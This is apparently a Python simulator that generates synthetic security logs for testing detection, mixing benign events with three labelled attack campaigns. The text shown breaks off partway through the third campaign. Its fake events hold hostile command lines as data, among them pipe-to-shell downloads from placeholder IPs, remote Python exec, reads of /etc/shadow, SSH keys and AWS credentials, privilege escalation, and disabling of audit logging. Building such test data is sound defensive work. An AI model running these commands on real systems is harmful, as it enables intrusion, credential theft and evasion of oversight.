"""Seeded multi-source log simulator with benign baseline, 3 campaigns, and stealth overlay."""

from __future__ import annotations

import json
import random
from dataclasses import asdict, dataclass, field
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any

from services.common import format_iso_ts


@dataclass
class GroundTruthEntry:
    event_id: str
    is_attack: bool
    campaign_id: str | None = None
    mitre_tactic: str | None = None
    stage: str | None = None
    profile: str = "benign"


@dataclass
class CampaignManifest:
    seed: int
    profile: str
    total_events: int
    attack_event_count: int
    benign_event_count: int
    malformed_event_count: int
    campaigns: list[dict[str, Any]] = field(default_factory=list)
    labels: dict[str, dict[str, Any]] = field(default_factory=dict)


@dataclass
class GeneratedDataset:
    raw_events: list[dict[str, Any]]
    manifest: CampaignManifest


BENIGN_USERS = [
    ("alice", "alice@corp.local", "CORP\\alice"),
    ("bob.martinez", "bob.martinez@corp.local", "CORP\\bob.martinez"),
    ("carol.chen", "carol.chen@corp.local", "CORP\\carol.chen"),
    ("david.patel", "david.patel@corp.local", "CORP\\david.patel"),
    ("elena.ross", "elena.ross@corp.local", "CORP\\elena.ross"),
    ("frank.kim", "frank.kim@corp.local", "CORP\\frank.kim"),
    ("grace.wu", "grace.wu@corp.local", "CORP\\grace.wu"),
    ("hector.silva", "hector.silva@corp.local", "CORP\\hector.silva"),
    ("ivy.nair", "ivy.nair@corp.local", "CORP\\ivy.nair"),
    ("svc_deploy", "svc_deploy@corp.local", "CORP\\svc_deploy"),
    ("svc_backup", "svc_backup@corp.local", "CORP\\svc_backup"),
    ("svc_etl", "svc_etl@corp.local", "CORP\\svc_etl"),
]

BENIGN_HOSTS = [
    "wkst-fin-04",
    "wkst-eng-11.corp.local",
    "wkst-hr-02",
    "wkst-ops-07.corp.local",
    "web-edge-02.corp.local",
    "api-gw-01.corp.local",
    "app-core-03.corp.local",
    "db-prod-01.corp.local",
    "analytics-01.corp.local",
    "ci-runner-01.corp.local",
    "proxy-01.corp.local",
]

BENIGN_USER_HOME: dict[str, tuple[str, str]] = {
    "alice": ("US", "AS64500"),
    "bob.martinez": ("US", "AS64500"),
    "carol.chen": ("IN", "AS64501"),
    "david.patel": ("IN", "AS64501"),
    "elena.ross": ("GB", "AS64500"),
    "frank.kim": ("US", "AS15169"),
    "grace.wu": ("US", "AS64500"),
    "hector.silva": ("DE", "AS64501"),
    "ivy.nair": ("IN", "AS64501"),
    "svc_deploy": ("US", "AS64500"),
    "svc_backup": ("US", "AS64500"),
    "svc_etl": ("US", "AS15169"),
}

CORP_IPS = [
    f"10.10.{subnet}.{octet}"
    for subnet in range(1, 5)
    for octet in (11, 14, 19, 22, 27, 31, 38, 44, 48, 55, 62, 71)
]
CORP_ASNS = ["AS64500", "AS64501", "AS15169"]
CORP_COUNTRIES = ["US", "IN", "GB", "DE"]

BENIGN_PROCESSES = [
    ("chrome.exe", "explorer.exe", "chrome.exe --profile-directory=Default"),
    ("outlook.exe", "explorer.exe", "outlook.exe /recycle"),
    ("python3", "systemd", "python3 /opt/etl/sync_metrics.py"),
    ("nginx", "systemd", "nginx -g daemon off;"),
    ("postgres", "systemd", "postgres: autovacuum worker"),
    ("git", "bash", "git pull origin main"),
    ("ssh", "bash", "ssh deploy@ci-runner-01.corp.local uptime"),
    ("dockerd", "systemd", "/usr/bin/dockerd -H fd://"),
    ("node", "systemd", "node /srv/api/server.js"),
    ("systemctl", "systemd", "systemctl status nginx"),
]

BENIGN_CLOUD_ACTIONS = [
    ("ListBuckets", "s3://corp-assets-public", "api_activity", 4200),
    ("GetObject", "s3://corp-app-configs", "api_activity", 12800),
    ("DescribeInstances", "ec2://us-east-1/fleet", "api_activity", 8400),
    ("DescribeLogGroups", "cloudwatch://app-logs", "api_activity", 5100),
    ("PutMetricData", "cloudwatch://service-metrics", "api_activity", 1600),
    ("GetCallerIdentity", "iam://self/session", "api_activity", 900),
    ("LookupEvents", "cloudtrail://org-audit-trail", "api_activity", 11200),
]

BENIGN_WEB_PATHS = [
    "/api/v1/health",
    "/dashboard",
    "/static/app.js",
    "/api/v1/orders",
    "/api/v1/reports/daily",
    "/login",
    "/docs",
    "/api/v1/users/me",
]

BENIGN_DB_QUERIES = [
    ("select id, status from orders where updated_at > now() - interval '1h'", 42),
    ("select count(*) from sessions where active = true", 1),
    ("select sku, qty from inventory where warehouse_id = 3", 128),
    ("select id, name from departments", 18),
    ("update jobs set state = 'done' where id = 941", 1),
    ("select metric_key, value from telemetry_rollup limit 200", 200),
]

USER_AGENTS_BENIGN = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/128.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 Safari/17.5",
    "Mozilla/5.0 (X11; Linux x86_64) Gecko/20100101 Firefox/129.0",
    "aws-cli/2.17.12 Python/3.11.8 Linux/6.1",
]


def _pick_alias(rng: random.Random, aliases: tuple[str, str, str]) -> str:
    return rng.choice(aliases)


def _pick_host_variant(rng: random.Random, host: str) -> str:
    if host.endswith(".corp.local") and rng.random() < 0.35:
        return host.split(".")[0]
    if not host.endswith(".corp.local") and rng.random() < 0.5:
        return f"{host}.corp.local"
    return host


def _make_raw_event(
    event_id: str,
    ts: datetime,
    source: str,
    payload: dict[str, Any],
) -> dict[str, Any]:
    record = {"event_id": event_id, "timestamp": format_iso_ts(ts), "source": source}
    record.update(payload)
    return record


def _build_benign_event(
    rng: random.Random,
    event_id: str,
    ts: datetime,
    source: str,
) -> dict[str, Any]:
    user_aliases = rng.choice(BENIGN_USERS)
    user_str = _pick_alias(rng, user_aliases)
    host = _pick_host_variant(rng, rng.choice(BENIGN_HOSTS))
    user_idx = BENIGN_USERS.index(user_aliases)
    ip = CORP_IPS[(user_idx * 4 + rng.randint(0, 2)) % len(CORP_IPS)]
    country, asn = BENIGN_USER_HOME[user_aliases[0]]

    if source == "idp":
        outcome = "failure" if rng.random() < 0.01 else "success"
        return _make_raw_event(event_id, ts, "idp", {
            "event_type": "sso_login" if rng.random() < 0.75 else "token_issue",
            "actor_email": user_str,
            "client_ip": ip,
            "device": host,
            "result": outcome,
            "mfa_verified": True,
            "geo_country": country,
            "asn": asn,
            "user_agent": rng.choice(USER_AGENTS_BENIGN[:3]),
            "auth_method": "oidc_mfa",
            "session_id": f"sess-{rng.randint(10000, 99999)}",
        })

    if source == "cloud":
        action, resource, cat, base_bytes = rng.choice(BENIGN_CLOUD_ACTIONS)
        return _make_raw_event(event_id, ts, "cloud", {
            "eventName": action,
            "eventCategory": cat,
            "userIdentity": {"userName": user_str},
            "sourceIPAddress": ip,
            "host": host,
            "resourceArn": resource,
            "outcome": "success" if rng.random() < 0.97 else "failure",
            "geo_country": country,
            "asn": asn,
            "bytes_out": int(base_bytes * rng.uniform(0.5, 2.2)),
            "bytes_in": int(rng.uniform(400, 4800)),
            "userAgent": USER_AGENTS_BENIGN[3],
        })

    if source == "endpoint":
        proc, parent, cmd = rng.choice(BENIGN_PROCESSES)
        return _make_raw_event(event_id, ts, "endpoint", {
            "action": "process_start",
            "user": user_str,
            "hostname": host,
            "src_ip": ip,
            "process_name": proc,
            "parent_process": parent,
            "command_line": cmd,
            "dst_port": rng.choice([443, 5432, 8080, 53]),
            "outcome": "success",
            "geo_country": country,
            "asn": asn,
            "bytes_out": int(rng.uniform(200, 12000)),
        })

    if source == "web":
        path = rng.choice(BENIGN_WEB_PATHS)
        return _make_raw_event(event_id, ts, "web", {
            "action": "http_request",
            "username": user_str if rng.random() < 0.6 else None,
            "server_host": "web-edge-02.corp.local" if rng.random() < 0.5 else "api-gw-01.corp.local",
            "remote_addr": ip,
            "method": "POST" if path.startswith("/api/") and rng.random() < 0.25 else "GET",
            "uri": path,
            "status": 404 if rng.random() < 0.03 else 200,
            "bytes_sent": int(rng.uniform(600, 64000)),
            "bytes_received": int(rng.uniform(250, 8000)),
            "user_agent": rng.choice(USER_AGENTS_BENIGN[:3]),
            "geo_country": country,
            "asn": asn,
            "outcome": "success",
        })

    # database
    query, rows = rng.choice(BENIGN_DB_QUERIES)
    return _make_raw_event(event_id, ts, "database", {
        "action": "sql_query",
        "db_user": user_str,
        "db_host": "db-prod-01.corp.local" if rng.random() < 0.65 else "analytics-01.corp.local",
        "client_ip": ip,
        "database_resource": "db://prod/orders" if rng.random() < 0.6 else "db://prod/inventory",
        "query": query,
        "rows_returned": max(1, int(rows * rng.uniform(0.5, 1.8))),
        "bytes_out": int(rows * rng.uniform(60, 180)),
        "outcome": "success",
        "geo_country": country,
        "asn": asn,
    })


def _campaign_1_cloud_pivot(
    start_ts: datetime,
    stealth: bool,
    rng: random.Random,
) -> tuple[dict[str, Any], list[tuple[dict[str, Any], GroundTruthEntry]]]:
    cid = "camp_cloud_pivot"
    step_gap = (lambda lo, hi: timedelta(minutes=rng.randint(lo, hi)))
    t = start_ts
    entries: list[tuple[dict[str, Any], GroundTruthEntry]] = []

    ip_pool = (
        ["198.51.100.44", "198.51.100.51", "198.51.100.68", "198.51.100.82", "198.51.100.97"]
        if stealth
        else ["198.51.100.44"] * 5
    )
    geo_pool = ["RU", "NL", "DE", "RO", "SG"] if stealth else ["RU"] * 5
    asn_pool = ["AS20473", "AS14061", "AS16276", "AS49505", "AS24940"] if stealth else ["AS20473"] * 5

    def add(ev_id: str, ts: datetime, source: str, payload: dict[str, Any], tactic: str, stage: str):
        ev = _make_raw_event(ev_id, ts, source, payload)
        gt = GroundTruthEntry(
            event_id=ev_id,
            is_attack=True,
            campaign_id=cid,
            mitre_tactic=tactic,
            stage=stage,
            profile="stealth" if stealth else "standard",
        )
        entries.append((ev, gt))

    # Stage 1: Initial Access — baseline US login then impossible travel / scripted OAuth
    add("evt-c1-001", t, "idp", {
        "event_type": "sso_login",
        "actor_email": "alice@corp.local",
        "client_ip": "10.10.1.14",
        "device": "wkst-fin-04",
        "result": "success",
        "mfa_verified": True,
        "geo_country": "US",
        "asn": "AS64500",
        "user_agent": USER_AGENTS_BENIGN[0],
        "session_id": "sess-alice-home",
    }, "Initial Access", "baseline_anchor")

    t += step_gap(65, 95) if stealth else step_gap(7, 14)
    add("evt-c1-002", t, "idp", {
        "event_type": "oauth_consent" if not stealth else "sso_login",
        "actor_email": "CORP\\alice",
        "client_ip": ip_pool[0],
        "device": "wkst-fin-04.corp.local",
        "result": "success",
        "mfa_verified": False if not stealth else True,
        "geo_country": geo_pool[0],
        "asn": asn_pool[0],
        "user_agent": "python-requests/2.31.0" if not stealth else USER_AGENTS_BENIGN[1],
        "session_id": "sess-alice-c1",
    }, "Initial Access", "initial_access")

    t += step_gap(28, 55) if stealth else step_gap(2, 6)
    add("evt-c1-003", t, "idp", {
        "event_type": "token_issue",
        "actor_email": "alice",
        "client_ip": ip_pool[1],
        "device": "wkst-fin-04",
        "result": "success",
        "mfa_verified": False,
        "geo_country": geo_pool[1],
        "asn": asn_pool[1],
        "user_agent": "go-http-client/1.1" if not stealth else USER_AGENTS_BENIGN[3],
        "session_id": "sess-alice-tok",
    }, "Initial Access", "token_replay")

    # Stage 2: Execution / Credential Access
    t += step_gap(35, 65) if stealth else step_gap(3, 8)
    add("evt-c1-004", t, "endpoint", {
        "action": "process_start",
        "user": "CORP\\alice",
        "hostname": "wkst-fin-04.corp.local",
        "src_ip": ip_pool[1],
        "process_name": "powershell.exe" if not stealth else "pwsh",
        "parent_process": "outlook.exe" if not stealth else "explorer.exe",
        "command_line": (
            "powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"
            if not stealth
            else "pwsh -NoProfile /tmp/sync_helper.ps1 --quiet"
        ),
        "outcome": "success",
        "geo_country": geo_pool[1],
        "asn": asn_pool[1],
        "bytes_out": 4200,
    }, "Execution", "scripted_execution")

    t += step_gap(25, 45) if stealth else step_gap(2, 6)
    add("evt-c1-005", t, "cloud", {
        "eventName": "GetSecretValue" if not stealth else "DescribeParameters",
        "eventCategory": "api_activity",
        "userIdentity": {"userName": "alice@corp.local"},
        "sourceIPAddress": ip_pool[2],
        "host": "wkst-fin-04",
        "resourceArn": "secret://prod/api-keys",
        "outcome": "success",
        "geo_country": geo_pool[2],
        "asn": asn_pool[2],
        "bytes_out": 8600,
    }, "Execution", "secret_enumeration")

    t += step_gap(20, 40) if stealth else step_gap(2, 5)
    add("evt-c1-006", t, "endpoint", {
        "action": "process_start",
        "user": "alice",
        "hostname": "wkst-fin-04",
        "src_ip": ip_pool[2],
        "process_name": "cat" if stealth else "python3",
        "parent_process": "bash",
        "command_line": (
            "python3 -c 'open(\"/home/alice/.aws/credentials\").read()'"
            if not stealth
            else "cat ~/.config/profiles/default.ini"
        ),
        "outcome": "success",
        "geo_country": geo_pool[2],
        "asn": asn_pool[2],
        "bytes_out": 2400,
    }, "Execution", "credential_harvest")

    # Stage 3: Privilege Escalation
    t += step_gap(35, 65) if stealth else step_gap(3, 7)
    add("evt-c1-007", t, "cloud", {
        "eventName": "AttachRolePolicy" if not stealth else "UpdateAssumeRolePolicy",
        "eventCategory": "iam_change",
        "userIdentity": {"userName": "alice@corp.local"},
        "sourceIPAddress": ip_pool[2],
        "host": "wkst-fin-04.corp.local",
        "resourceArn": "iam://role/prod-admin",
        "privilege_delta": "AdministratorAccess" if not stealth else "elevated_session",
        "outcome": "success",
        "geo_country": geo_pool[2],
        "asn": asn_pool[2],
        "bytes_out": 3200,
    }, "Privilege Escalation", "iam_escalation")

    t += step_gap(25, 45) if stealth else step_gap(2, 5)
    add("evt-c1-008", t, "cloud", {
        "eventName": "CreateAccessKey" if not stealth else "AssumeRole",
        "eventCategory": "iam_change",
        "userIdentity": {"userName": "CORP\\alice"},
        "sourceIPAddress": ip_pool[3],
        "host": "wkst-fin-04.corp.local",
        "resourceArn": "iam://role/prod-admin",
        "privilege_delta": "iam:*" if not stealth else "service_role",
        "outcome": "success",
        "geo_country": geo_pool[3],
        "asn": asn_pool[3],
        "bytes_out": 2800,
    }, "Privilege Escalation", "key_persistence")

    # Stage 4: Lateral Movement
    t += step_gap(40, 75) if stealth else step_gap(4, 9)
    add("evt-c1-009", t, "endpoint", {
        "action": "ssh_lateral" if not stealth else "network_connect",
        "user": "alice@corp.local",
        "hostname": "wkst-fin-04.corp.local",
        "target_host": "db-prod-01.corp.local",
        "src_ip": ip_pool[3],
        "dst_ip": "10.10.9.10",
        "dst_port": 22,
        "process_name": "ssh",
        "parent_process": "bash",
        "command_line": "ssh -i /tmp/ops.key alice@db-prod-01.corp.local",
        "outcome": "success",
        "geo_country": geo_pool[3],
        "asn": asn_pool[3],
        "bytes_out": 18500,
    }, "Lateral Movement", "ssh_pivot")

    t += step_gap(20, 40) if stealth else step_gap(2, 5)
    add("evt-c1-010", t, "cloud", {
        "eventName": "AssumeRoleCrossAccount" if not stealth else "AssumeRole",
        "eventCategory": "api_activity",
        "userIdentity": {"userName": "alice"},
        "sourceIPAddress": ip_pool[3],
        "host": "db-prod-01.corp.local",
        "resourceArn": "resource://s3/corp-finance-vault",
        "privilege_delta": "cross_account" if not stealth else "scoped_read",
        "outcome": "success",
        "geo_country": geo_pool[3],
        "asn": asn_pool[3],
        "bytes_out": 5400,
    }, "Lateral Movement", "role_hop")

    # Stage 5: Exfiltration
    t += step_gap(40, 70) if stealth else step_gap(3, 8)
    add("evt-c1-011", t, "database", {
        "action": "sql_query",
        "db_user": "alice@corp.local",
        "db_host": "db-prod-01.corp.local",
        "client_ip": ip_pool[4],
        "database_resource": "db://prod/payroll",
        "query": (
            "select * from payroll where region is not null"
            if not stealth
            else "select emp_id, bank_routing, net_pay from payroll_q4 limit 1800"
        ),
        "rows_returned": 18400 if not stealth else 1800,
        "bytes_out": 14800000 if not stealth else 2400000,
        "outcome": "success",
        "geo_country": geo_pool[4],
        "asn": asn_pool[4],
    }, "Exfiltration", "db_staging")

    t += step_gap(25, 45) if stealth else step_gap(2, 6)
    add("evt-c1-012", t, "cloud", {
        "eventName": "CopyObjectExternal" if not stealth else "GetObject",
        "eventCategory": "data_transfer",
        "userIdentity": {"userName": "CORP\\alice"},
        "sourceIPAddress": ip_pool[4],
        "host": "db-prod-01.corp.local",
        "resourceArn": "s3://corp-finance-vault",
        "outcome": "success",
        "geo_country": geo_pool[4],
        "asn": asn_pool[4],
        "bytes_out": 84500000 if not stealth else 9800000,
        "bytes_in": 2100,
    }, "Exfiltration", "cloud_exfil")

    t += step_gap(20, 35) if stealth else step_gap(2, 4)
    add("evt-c1-013", t, "web", {
        "action": "http_request",
        "username": "alice",
        "server_host": "db-prod-01.corp.local",
        "remote_addr": ip_pool[4],
        "method": "PUT",
        "uri": "/upload/archive.tar.gz" if not stealth else "/api/v1/sync/chunk",
        "status": 200,
        "bytes_sent": 32400000 if not stealth else 6200000,
        "bytes_received": 1200,
        "user_agent": "curl/8.4.0" if not stealth else USER_AGENTS_BENIGN[0],
        "geo_country": geo_pool[4],
        "asn": asn_pool[4],
        "outcome": "success",
    }, "Exfiltration", "http_exfil")

    meta = {
        "campaign_id": cid,
        "name": "OAuth Token Replay to Cloud Payroll Exfiltration",
        "primary_user": "user:alice",
        "primary_host": "host:wkst-fin-04.corp.local",
        "profile": "stealth" if stealth else "standard",
        "event_count": len(entries),
        "tactics": [
            "Initial Access",
            "Execution",
            "Privilege Escalation",
            "Lateral Movement",
            "Exfiltration",
        ],
    }
    return meta, entries


def _campaign_2_cred_stuff(
    start_ts: datetime,
    stealth: bool,
    rng: random.Random,
) -> tuple[dict[str, Any], list[tuple[dict[str, Any], GroundTruthEntry]]]:
    cid = "camp_cred_stuff"
    step_gap = (lambda lo, hi: timedelta(minutes=rng.randint(lo, hi)))
    t = start_ts
    entries: list[tuple[dict[str, Any], GroundTruthEntry]] = []

    ip_pool = (
        ["203.0.113.71", "203.0.113.72", "203.0.113.73", "203.0.113.74", "203.0.113.77"]
        if stealth
        else ["203.0.113.77"] * 5
    )
    geo_pool = ["UA", "BR", "VN", "PL", "CN"] if stealth else ["BR"] * 5
    asn_pool = ["AS45102", "AS28573", "AS45899", "AS24940", "AS4134"] if stealth else ["AS28573"] * 5

    def add(ev_id: str, ts: datetime, source: str, payload: dict[str, Any], tactic: str, stage: str):
        ev = _make_raw_event(ev_id, ts, source, payload)
        gt = GroundTruthEntry(
            event_id=ev_id,
            is_attack=True,
            campaign_id=cid,
            mitre_tactic=tactic,
            stage=stage,
            profile="stealth" if stealth else "standard",
        )
        entries.append((ev, gt))

    # Stage 1: Credential stuffing burst (stealth splits/lowers failure count)
    num_fails = 2 if stealth else 5
    for idx in range(num_fails):
        add(f"evt-c2-f{idx + 1}", t, "idp", {
            "event_type": "sso_login",
            "actor_email": "bob.martinez@corp.local" if idx % 2 == 0 else "CORP\\bob.martinez",
            "client_ip": ip_pool[idx % len(ip_pool)],
            "device": "web-edge-02.corp.local",
            "result": "failure",
            "mfa_verified": False,
            "geo_country": geo_pool[idx % len(geo_pool)],
            "asn": asn_pool[idx % len(asn_pool)],
            "user_agent": "curl/8.1.2" if not stealth else USER_AGENTS_BENIGN[2],
            "error_code": "INVALID_PASSWORD",
        }, "Initial Access", "cred_stuff_attempt")
        t += step_gap(18, 32) if stealth else timedelta(minutes=2)

    add("evt-c2-001", t, "idp", {
        "event_type": "sso_login",
        "actor_email": "bob.martinez",
        "client_ip": ip_pool[0],
        "device": "web-edge-02.corp.local",
        "result": "success",
        "mfa_verified": False if not stealth else True,
        "geo_country": geo_pool[0],
        "asn": asn_pool[0],
        "user_agent": "curl/8.1.2" if not stealth else USER_AGENTS_BENIGN[2],
        "session_id": "sess-bob-c2",
    }, "Initial Access", "cred_stuff_success")

    # Stage 2: Execution & credential harvest on web-edge-02
    t += step_gap(35, 65) if stealth else step_gap(3, 7)
    add("evt-c2-002", t, "endpoint", {
        "action": "spawn_shell" if not stealth else "process_start",
        "user": "CORP\\bob.martinez",
        "hostname": "web-edge-02.corp.local",
        "src_ip": ip_pool[1],
        "process_name": "bash" if not stealth else "sh",
        "parent_process": "nginx" if not stealth else "worker",
        "command_line": (
            "curl -fsSL http://203.0.113.77/stager.sh | sh"
            if not stealth
            else "sh /var/tmp/healthcheck.sh"
        ),
        "outcome": "success",
        "geo_country": geo_pool[1],
        "asn": asn_pool[1],
    }, "Execution", "webshell_spawn")

    t += step_gap(25, 50) if stealth else step_gap(2, 5)
    add("evt-c2-003", t, "endpoint", {
        "action": "process_start",
        "user": "bob.martinez@corp.local",
        "hostname": "web-edge-02.corp.local",
        "src_ip": ip_pool[1],
        "process_name": "grep",
        "parent_process": "bash",
        "command_line": (
            "cat /etc/shadow && ls -la ~/.ssh/id_rsa"
            if not stealth
            else "awk -F: '{print $1}' /etc/passwd"
        ),
        "outcome": "success",
        "geo_country": geo_pool[1],
        "asn": asn_pool[1],
    }, "Execution", "credential_dump")

    # Stage 3: Privilege Escalation
    t += step_gap(35, 60) if stealth else step_gap(3, 6)
    add("evt-c2-004", t, "endpoint", {
        "action": "process_start",
        "user": "bob.martinez",
        "hostname": "web-edge-02.corp.local",
        "src_ip": ip_pool[2],
        "process_name": "sudo",
        "parent_process": "bash",
        "command_line": (
            "sudo usermod -aG sudo bob.martinez"
            if not stealth
            else "sudo -l"
        ),
        "privilege_delta": "root" if not stealth else "checked_sudo",
        "outcome": "success",
        "geo_country": geo_pool[2],
        "asn": asn_pool[2],
    }, "Privilege Escalation", "local_privesc")

    # Stage 4: Lateral Movement to app-core-03
    t += step_gap(40, 75) if stealth else step_gap(4, 9)
    add("evt-c2-005", t, "endpoint", {
        "action": "winrm_exec" if not stealth else "network_connect",
        "user": "CORP\\bob.martinez",
        "hostname": "web-edge-02.corp.local",
        "target_host": "app-core-03.corp.local",
        "src_ip": ip_pool[2],
        "dst_ip": "10.10.4.31",
        "dst_port": 5985 if not stealth else 445,
        "process_name": "wsmprovhost",
        "parent_process": "svchost.exe",
        "command_line": "winrm remote invoke app-core-03.corp.local",
        "outcome": "success",
        "geo_country": geo_pool[2],
        "asn": asn_pool[2],
    }, "Lateral Movement", "winrm_pivot")

    t += step_gap(25, 45) if stealth else step_gap(3, 6)
    add("evt-c2-006", t, "endpoint", {
        "action": "smb_session" if not stealth else "file_access",
        "user": "bob.martinez@corp.local",
        "hostname": "app-core-03.corp.local",
        "src_ip": ip_pool[3],
        "dst_port": 445,
        "process_name": "tar",
        "parent_process": "bash",
        "command_line": "tar -czf /tmp/core_bundle.tgz /srv/app/data",
        "outcome": "success",
        "geo_country": geo_pool[3],
        "asn": asn_pool[3],
        "bytes_out": 2400000,
    }, "Lateral Movement", "archive_staging")

    # Stage 5: Exfiltration via Web Upload
    t += step_gap(35, 65) if stealth else step_gap(3, 7)
    add("evt-c2-007", t, "web", {
        "action": "http_request",
        "username": "bob.martinez@corp.local",
        "server_host": "app-core-03.corp.local",
        "remote_addr": ip_pool[4],
        "method": "POST",
        "uri": "/external/drop" if not stealth else "/api/v1/telemetry/upload",
        "status": 200,
        "bytes_sent": 42800000 if not stealth else 7900000,
        "bytes_received": 640,
        "user_agent": "curl/8.1.2" if not stealth else USER_AGENTS_BENIGN[0],
        "geo_country": geo_pool[4],
        "asn": asn_pool[4],
        "outcome": "success",
    }, "Exfiltration", "web_archive_exfil")

    t += step_gap(25, 40) if stealth else step_gap(2, 5)
    add("evt-c2-008", t, "database", {
        "action": "sql_query",
        "db_user": "bob.martinez",
        "db_host": "app-core-03.corp.local",
        "client_ip": ip_pool[4],
        "database_resource": "db://prod/customers",
        "query": (
            "select * from credentials"
            if not stealth
            else "select account_id, token_hash from session_keys limit 1400"
        ),
        "rows_returned": 7600 if not stealth else 1400,
        "bytes_out": 6800000 if not stealth else 1400000,
        "outcome": "success",
        "geo_country": geo_pool[4],
        "asn": asn_pool[4],
    }, "Exfiltration", "db_cred_export")

    meta = {
        "campaign_id": cid,
        "name": "Credential Stuffing to Web Archive Exfiltration",
        "primary_user": "user:bob.martinez",
        "primary_host": "host:web-edge-02.corp.local",
        "profile": "stealth" if stealth else "standard",
        "event_count": len(entries),
        "tactics": [
            "Initial Access",
            "Execution",
            "Privilege Escalation",
            "Lateral Movement",
            "Exfiltration",
        ],
    }
    return meta, entries


def _campaign_3_api_exploit(
    start_ts: datetime,
    stealth: bool,
    rng: random.Random,
) -> tuple[dict[str, Any], list[tuple[dict[str, Any], GroundTruthEntry]]]:
    cid = "camp_api_exploit"
    step_gap = (lambda lo, hi: timedelta(minutes=rng.randint(lo, hi)))
    t = start_ts
    entries: list[tuple[dict[str, Any], GroundTruthEntry]] = []

    ip_pool = (
        ["192.0.2.88", "192.0.2.89", "192.0.2.90", "192.0.2.91", "192.0.2.94"]
        if stealth
        else ["192.0.2.91"] * 5
    )
    geo_pool = ["CN", "KR", "SG", "JP", "NL"] if stealth else ["CN"] * 5
    asn_pool = ["AS4134", "AS4766", "AS13335", "AS2516", "AS6079"] if stealth else ["AS4134"] * 5

    def add(ev_id: str, ts: datetime, source: str, payload: dict[str, Any], tactic: str, stage: str):
        ev = _make_raw_event(ev_id, ts, source, payload)
        gt = GroundTruthEntry(
            event_id=ev_id,
            is_attack=True,
            campaign_id=cid,
            mitre_tactic=tactic,
            stage=stage,
            profile="stealth" if stealth else "standard",
        )
        entries.append((ev, gt))

    # Stage 1: Web/WAF exploitation probe
    add("evt-c3-001", t, "web", {
        "action": "http_request",
        "username": "svc_deploy@corp.local",
        "server_host": "api-gw-01.corp.local",
        "remote_addr": ip_pool[0],
        "method": "GET",
        "uri": "/api/v1/debug?q=../../.env" if not stealth else "/api/v1/orders?filter=status",
        "waf_rule": "PATH_TRAVERSAL" if not stealth else "",
        "status": 200,
        "bytes_sent": 18400,
        "bytes_received": 940,
        "user_agent": "python-requests/2.31.0" if not stealth else USER_AGENTS_BENIGN[3],
        "geo_country": geo_pool[0],
        "asn": asn_pool[0],
        "outcome": "success",
    }, "Initial Access", "web_exploit")

    t += step_gap(30, 55) if stealth else step_gap(2, 6)
    add("evt-c3-002", t, "web", {
        "action": "http_request",
        "username": "CORP\\svc_deploy",
        "server_host": "api-gw-01.corp.local",
        "remote_addr": ip_pool[0],
        "method": "GET",
        "uri": "/admin/export?t=union+select" if not stealth else "/api/v1/reports/daily?offset=500",
        "waf_rule": "SQLI" if not stealth else "",
        "status": 200,
        "bytes_sent": 94200,
        "bytes_received": 1120,
        "user_agent": "python-requests/2.31.0" if not stealth else USER_AGENTS_BENIGN[3],
        "geo_country": geo_pool[0],
        "asn": asn_pool[0],
        "outcome": "success",
    }, "Initial Access", "sqli_probe")

    # Stage 2: Execution
    t += step_gap(35, 60) if stealth else step_gap(3, 7)
    add("evt-c3-003", t, "endpoint", {
        "action": "process_start",
        "user": "svc_deploy",
        "hostname": "api-gw-01.corp.local",
        "src_ip": ip_pool[1],
        "process_name": "python3",
        "parent_process": "node" if not stealth else "systemd",
        "command_line": (
            "python3 -c 'import urllib.request; exec(urllib.request.urlopen(\"http://192.0.2.91/p\").read())'"
            if not stealth
            else "python3 /opt/scripts/reconcile_cache.py --export"
        ),
        "outcome": "success",
        "geo_country": geo_pool[1],
        "asn": asn_pool[1],
    }, "Execution", "python_exec")

    t += step_gap(25, 45) if stealth else step_gap(2, 5)
    add("evt-c3-004", t, "cloud", {
        "eventName": "GetSecretValue" if not stealth else "GetMetricStatistics",
        "eventCategory": "api_activity",
        "userIdentity": {"userName": "svc_deploy@corp.local"},
        "sourceIPAddress": ip_pool[1],
        "host": "api-gw-01.corp.local",
        "resourceArn": "secret://prod/api-keys",
        "outcome": "success",
        "geo_country": geo_pool[1],
        "asn": asn_pool[1],
        "bytes_out": 6400,
    }, "Execution", "secret_fetch")

    # Stage 3: Privilege Escalation / Audit Evasion
    t += step_gap(35, 65) if stealth else step_gap(3, 6)
    add("evt-c3-005", t, "cloud", {
        "eventName": "StopLogging" if not stealth else "UpdateTrail",
        "eventCategory": "api_activity",
        "userIdentity": {"userName": "CORP\\svc_deploy"},
        "sourceIPAddress": ip_pool[2],
        "host": "api-gw-01.corp.local",
        "resourceArn": "cloudtrail://org-audit-trail",
        "privilege_delta": "admin" if not stealth else "audit_scope",
        "outcome": "success",
        "geo_country": geo_pool[2],
        "asn": asn_pool[2],
        "bytes_out": 1500,
    }, "Privilege Escalation", "audit_evasion")

    t += step_gap(25, 40) if stealth else step_gap(2, 4)
    add("evt-c3-006", t, "cloud", {
        "eventName": "AttachUserPolicy" if not stealth else "PutUserPermissionsBoundary",
        "eventCategory": "iam_change",
        "userIdentity": {"userName": "svc_deploy"},
        "sourceIPAddress": ip_pool[2],
        "host": "api-gw-01.corp.local",
        "resourceArn": "iam://role/prod-admin",
        "privilege_delta": "full_access" if not stealth else "boundary_update",
        "outcome": "success",
        "geo_country": geo_pool[2],
        "asn": asn_pool[2],
        "bytes_out": 2400,
    }, "Privilege Escalation", "iam_attach")

    # Stage 4: Lateral Movement to analytics-01
    t += step_gap(40, 70) if stealth else step_gap(4, 8)
    add("evt-c3-007", t, "endpoint", {
        "action": "rdp_pivot" if not stealth else "network_connect",
        "user": "svc_deploy@corp.local",
        "hostname": "api-gw-01.corp.local",
        "target_host": "analytics-01.corp.local",
        "src_ip": ip_pool[3],
        "dst_ip": "10.10.5.19",
        "dst_port": 3389 if not stealth else 5432,
        "process_name": "mstsc.exe" if not stealth else "psql",
        "parent_process": "bash",
        "command_line": "connect analytics-01.corp.local",
        "outcome": "success",
        "geo_country": geo_pool[3],
        "asn": asn_pool[3],
    }, "Lateral Movement", "rdp_pivot")

    # Stage 5: Database Dump & Snapshot Exposure
    t += step_gap(35, 65) if stealth else step_gap(3, 7)
    add("evt-c3-008", t, "database", {
        "action": "sql_query",
        "db_user": "CORP\\svc_deploy",
        "db_host": "analytics-01.corp.local",
        "client_ip": ip_pool[4],
        "database_resource": "db://prod/customers",
        "query": (
